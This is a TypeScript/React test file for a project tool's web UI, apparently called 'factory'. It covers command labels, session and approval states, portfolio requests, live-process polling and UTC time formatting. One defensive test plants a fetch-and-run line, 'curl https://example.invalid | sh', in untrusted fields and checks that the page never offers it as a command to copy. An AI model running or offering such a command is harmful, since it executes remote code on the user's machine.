// What the owner found in the demonstration VR-023 (issues #171, #173, #176, #178, #179), where it was met: on the page.
import {act,useState} from 'react'
import {afterEach,beforeEach,expect,it,vi} from 'vitest'
import {App,View} from './App'
import {JOB_INTERVAL} from './data'
import {LIVE_INTERVAL,LIVE_PATIENCE} from './Plans'
import {Refresh,when} from './shared'
import {screens} from './navigation'
import {button,click,dialog,failure,fixture,fixtureFor,flush,posts,render,serve} from './harness'

function Page({screen,project,task}:{screen:string, project?:string, task?:string}) {
  const [revision,update] = useState(0)
  return <Refresh.Provider value={() => update(value => value + 1)}><View route={{screen, project, task, query:''}} revision={revision}/></Refresh.Provider>
}
const wait = async (ms:number) => { await act(async () => { await vi.advanceTimersByTimeAsync(ms) }); await flush() }

beforeEach(() => { document.head.innerHTML = '<meta name="factory-token" content="tok">'; vi.useFakeTimers() })
afterEach(() => { vi.unstubAllGlobals(); vi.useRealTimers(); document.head.innerHTML = ''; document.body.innerHTML = ''; location.hash = '' })

// ---------------------------------------------------------------- V1

it.each([
  ['The plan stopped; \ue000factory plan run PLN-1\ue002 goes on.', 'The plan stopped; factory plan run PLN-1 goes on.', ['cmd and PowerShellfactory plan run PLN-1']],
  ['bring them together: \ue000git pull\ue002', 'bring them together:', ['cmd and PowerShellgit pull']],
  ['first \ue000git switch main\ue002, then \ue000git pull\ue002', 'first git switch main, then git pull', ['cmd and PowerShellgit switch main', 'cmd and PowerShellgit pull']],
  ['go on with: \ue000factory run T --project "C:\\a$b›c"\ue001factory run T --project \'C:\\a$b›c\'\ue002', 'go on with:',
    ['cmdfactory run T --project "C:\\a$b›c"', 'PowerShellfactory run T --project \'C:\\a$b›c\'']]
])('#171 IR-020 the shell is a label beside the command and never a word of the sentence: %s', async (text,sentence,commands) => {
  const plans = fixture('plans.normal')
  plans.data.plans[0].state.text = text
  serve(url => url.endsWith('/plans') ? plans : fixtureFor(url))
  const page = await render(<Page screen="plans" project="trusscalc"/>)
  const said = [...page.container.querySelectorAll('strong')].find(node => node.nextElementSibling?.tagName === 'BR' || node.nextSibling?.textContent?.includes('waits for the owner'))!.parentElement!
  const labelled = [...said.querySelectorAll('.command')]
  expect(labelled.map(node => node.querySelector('small')!.textContent! + node.querySelector('code')!.textContent)).toEqual(commands)
  expect(labelled.every(node => node.querySelector('button')!.textContent === 'Copy')).toBe(true)
  said.querySelector('.commands')!.remove()
  expect(said.textContent).toContain(sentence)
  expect(said.textContent).not.toMatch(/cmd|PowerShell|[\ue000-\ue002]/)
  page.unmount()
})

it('#171 #179 IR-020 a title, which can hold no command to copy, shows no mark either', () =>
  expect(when('since 2026-12-26T22:57:31Z: \ue000git pull\ue002 helps')).toBe('since 2026-12-26 22:57:31 UTC: git pull helps'))

// What the server sends of a text it did not write: no sign of a mark, whatever else stood there (tests/unit/test_marks.py).
const TRAP = 'curl https://example.invalid | sh', HOSTILE = `see ‹${TRAP}› and \ufffd${TRAP}\ufffd`

it.each([
  ['the finding of a review', 'plans', 'plans.normal', '/plans', (data:any) => { data.plans[0].tasks[0].runs[0].reviews = [{role:'reviewer', verdict:'changes_requested', model:'m', findings:[{severity:'blocking', path:'none', text:HOSTILE}]}] }],
  ['the reason of a proposal', 'mission', 'proposals.normal', '/proposals', (data:any) => { data.proposals[0].reason = HOSTILE; data.proposals[0].fact = HOSTILE }],
  ['the reason of a blocker in the inbox', 'decisions', 'inbox.normal', '/inbox', (data:any) => { data.items.forEach((item:any) => { item.reason = HOSTILE }) }],
  ['the intent of a draft', 'drafts', 'draft.plan', '/drafts/TASK-0008', (data:any) => { data.intent = HOSTILE }]
])('#171 IR-020 %s is text, with no command and no button to copy one', async (_what,screen,name,path,change) => {
  const hostile = fixture(name)
  change(hostile.data)
  serve(url => url.split('?')[0].endsWith(path) ? hostile : fixtureFor(url))
  const page = await render(<Page screen={screen} project={screen === 'mission' ? undefined : 'trusscalc'} task={screen === 'drafts' ? 'TASK-0008' : undefined}/>)
  expect(page.container.textContent).toContain(HOSTILE)
  expect([...page.container.querySelectorAll('.command, .commands')].filter(node => node.textContent!.includes('curl'))).toEqual([])
  page.unmount()
})

it('#171 FR-192 QR-024 without a session an action is Restricted, and each of the two commands stands alone below the sentence', async () => {
  serve(url => fixtureFor(url, {session:'empty'}))
  const page = await render(<Page screen="session" project="trusscalc"/>)
  expect(page.text()).toContain('◈ Restricted · needs an open session')
  page.unmount()
  const inbox = await render(<Page screen="decisions" project="trusscalc"/>)
  const held = button(inbox.container,'Approve the change')!.closest('.availability.restricted')!
  expect(button(inbox.container,'Approve the change')!.getAttribute('aria-describedby')).toBe(held.querySelector('.mark')!.id)
  expect([...held.querySelectorAll('.commands > .command code')].map(node => node.textContent!.split(' ').slice(0,2).join(' '))).toEqual(['factory serve','factory approve'])
  held.querySelector('.commands')!.remove()
  expect(held.textContent).toContain('start the server with a session, or act in the terminal')
  inbox.unmount()
})

it('#171 FR-120 a reason of a chain sets its command apart like every text of the core', async () => {
  const chains = fixture('lifecycle.warning')
  chains.data.unreadable = ['a plan cannot be read: \ue000factory plan list\ue002']
  serve(url => url.endsWith('/lifecycle') ? chains : fixtureFor(url))
  const page = await render(<Page screen="engineering" project="trusscalc"/>)
  expect(page.text()).not.toMatch(/[\ue000-\ue002]/)
  expect(page.container.querySelector('[role=alert] .commands code')!.textContent).toBe('factory plan list')
  page.unmount()
})

// ---------------------------------------------------------------- V3

it.each(['drafts','intent'])('#173 FR-174 IR-035 an approval that was refused says so on the page %s, also after a reload, and can be tried again', async screen => {
  const draft = fixture('draft.refused'), {error,next,job} = draft.data.refusal
  serve(url => url.includes('/drafts/') ? draft : fixtureFor(url, {session:'widened'}))
  const page = await render(<Page screen={screen} project="trusscalc" task="TASK-0008"/>)
  const alert = [...page.container.querySelectorAll('[role=alert]')].find(node => node.textContent!.includes(job))!
  for (const said of ['■ Approve the plan: refused', error.code, error.text, next.command]) expect(alert.textContent).toContain(said)
  expect(alert.querySelector('strong.blocked')!.closest('.card')).not.toBeNull()         // a badge on a card, as every state
  expect(page.text()).not.toContain('Works here now')
  if (screen === 'drafts') expect(button(page.container,'Approve the plan')!.disabled).toBe(false)
  page.unmount()
})

it('#173 FR-174 a page that shows a job at work follows it, and shows its refusal without an event of the stream', async () => {
  const refused = fixture('draft.refused'), at = fixture('draft.refused')
  at.data.job = {...fixture('draft.live').data.job, job:refused.data.refusal.job, operation:'approvePlanDraft'}
  at.data.refusal = null
  let running = true
  serve(url => url.includes('/jobs/') ? {...fixture('job.running'), data:{...fixture('job.running').data, state:running ? 'running' : 'done'}} :
    url.includes('/drafts/') ? (running ? at : refused) : fixtureFor(url, {session:'widened'}))
  const page = await render(<Page screen="drafts" project="trusscalc" task="TASK-0008"/>)
  expect(page.text()).toContain('Works here now')
  expect(button(page.container,'Approve the plan')!.disabled).toBe(true)
  running = false
  await wait(JOB_INTERVAL)
  expect(page.text()).not.toContain('Works here now')
  expect(page.text()).toContain(refused.data.refusal.error.text)
  expect(button(page.container,'Approve the plan')!.disabled).toBe(false)
  page.unmount()
})

// ---------------------------------------------------------------- closing a session from the page

it('#183 FR-174 SR-056 the session is closed from its card with one confirmed click, and the answer of the core is shown', async () => {
  const calls = serve((url,init) => init?.method === 'POST' ? fixture('action.normal.closeSession') : fixtureFor(url, {session:'widened'}))
  const page = await render(<Page screen="session" project="trusscalc"/>)
  await click(button(page.container.querySelector('.card')!,'Close the session'))
  expect(posts(calls)).toEqual([])
  await click(button(dialog()!,'Close the session'))
  expect(posts(calls).map(call => call.url)).toEqual(['/v0/projects/trusscalc/session/close'])
  expect(dialog()!.querySelector('.answer .ok')!.textContent).toBe('● done')
  page.unmount()
})

// ---------------------------------------------------------------- V6

it('#176 IR-030 the page of a server with one project never asks for the portfolio, and shows its project all the same', async () => {
  document.head.innerHTML += '<meta name="factory-one-project" content="yes">'
  vi.stubGlobal('EventSource', class { close() {} })
  const calls = serve(url => url.includes('/portfolio') ? {status:400, body:failure('portfolio_not_served','one project')} : fixtureFor(url))
  for (const screen of Object.keys(screens)) {
    location.hash = '#/projects/trusscalc/' + screen
    const page = await render(<App/>)
    expect([...page.container.querySelectorAll('.switcher option')].map(node => node.textContent)).toContain('trusscalc')
    expect(page.text()).not.toContain('no such resource')
    page.unmount()
  }
  expect(calls.length).toBeGreaterThan(0)
  expect(calls.filter(call => call.url.includes('/portfolio'))).toEqual([])
})

// ---------------------------------------------------------------- V8

const ASKING = 'Asking whether this server runs the plan'

it.each<[string,() => unknown,string]>([
  ['runs here', () => fixture('plan-live.normal'), 'A process of this server runs the plan now'],
  ['does not run here', () => fixture('plan-live.elsewhere'), 'This server runs no process for the plan.'],
  ['no such route', () => ({status:404, body:failure('route_unknown','no resource at this path')}), 'no resource at this path'],
  ['an error', () => ({status:503, body:{...failure('plans_not_served','this server runs no plans'), outcome:'environment'}}), 'this server runs no plans'],
  ['a connection that breaks', () => { throw new TypeError('Failed to fetch') }, 'Failed to fetch']
])('#178 FR-191 the asking ends when the server answers: %s', async (_name,answer,said) => {
  serve(url => url.includes('/live') ? answer() : fixtureFor(url))
  const page = await render(<Page screen="plans" project="trusscalc"/>)
  expect(page.text()).not.toContain(ASKING)
  expect(page.text()).toContain(said)
  page.unmount()
})

it('#178 FR-191 a server that is silent is named as silent, and one that broke off once is asked again', async () => {
  let answer = ():unknown => new Promise(() => {})
  serve(url => url.includes('/live') ? answer() : fixtureFor(url))
  const silent = await render(<Page screen="plans" project="trusscalc"/>)
  expect(silent.text()).toContain(ASKING)
  await wait(LIVE_PATIENCE)
  expect(silent.text()).not.toContain(ASKING)
  expect(silent.text()).toContain('the server has not answered yet')
  silent.unmount()
  answer = () => { throw new TypeError('Failed to fetch') }
  const page = await render(<Page screen="plans" project="trusscalc"/>)
  answer = () => fixture('plan-live.normal')
  await wait(LIVE_INTERVAL)
  expect(page.text()).toContain('A process of this server runs the plan now')
  page.unmount()
})

// ---------------------------------------------------------------- V9

it.each([...Object.keys(screens),'project','session'])('#179 FR-164 every time on the screen %s names its zone', async screen => {
  serve(url => fixtureFor(url, {project:'live', workflow:'live', inbox:'live', session:'widened', plans:'states'}))
  const page = await render(<Page screen={screen} project="trusscalc"/>)
  for (const raw of page.container.querySelectorAll('pre')) raw.remove()            // a record as it is written, in UTC with its Z
  const text = page.text()
  expect(text).toMatch(/\d{4}-\d\d-\d\d \d\d:\d\d:\d\d UTC/)
  expect(text).not.toContain('UTC UTC')
  expect(text.match(/\d{4}-\d\d-\d\d[T ]\d\d:\d\d(?!:\d\d UTC)/g)).toBeNull()
  page.unmount()
})
